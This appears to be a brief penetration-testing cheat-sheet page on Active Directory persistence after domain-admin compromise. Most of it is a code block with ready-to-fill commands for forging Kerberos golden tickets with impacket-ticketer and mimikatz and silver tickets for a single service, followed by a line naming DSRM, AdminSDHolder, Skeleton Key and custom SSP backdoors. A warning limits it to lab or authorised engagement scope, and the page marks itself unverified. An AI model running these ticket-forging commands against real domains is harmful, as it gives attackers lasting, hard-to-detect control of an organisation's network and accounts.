---
title: Domain persistence
description: Golden and silver tickets and other post-DA persistence, for lab or engagement scope only.
status: unverified
origin: privilege-escalation/active-directory-privesc.md §12
related:
  - post-exploitation/persistence
  - active-directory/credential-access
---

> [!WARNING]
> Post-DA, lab/engagement scope only. Document every change and clean up per the Rules of Engagement.

```bash
# Golden ticket (needs krbtgt hash + domain SID)
impacket-ticketer -nthash KRBTGT_NTHASH -domain-sid S-1-5-21-... -domain DOMAIN Administrator
C:\> mimikatz "kerberos::golden /user:Administrator /domain:DOMAIN /sid:SID /krbtgt:HASH /ptt"
# Silver ticket (service NT hash — forge TGS for one service)
impacket-ticketer -nthash SERVICE_HASH -domain-sid SID -domain DOMAIN -spn cifs/HOST USER
# DSRM, AdminSDHolder, Skeleton Key, custom SSP — document & clean up per RoE.
```
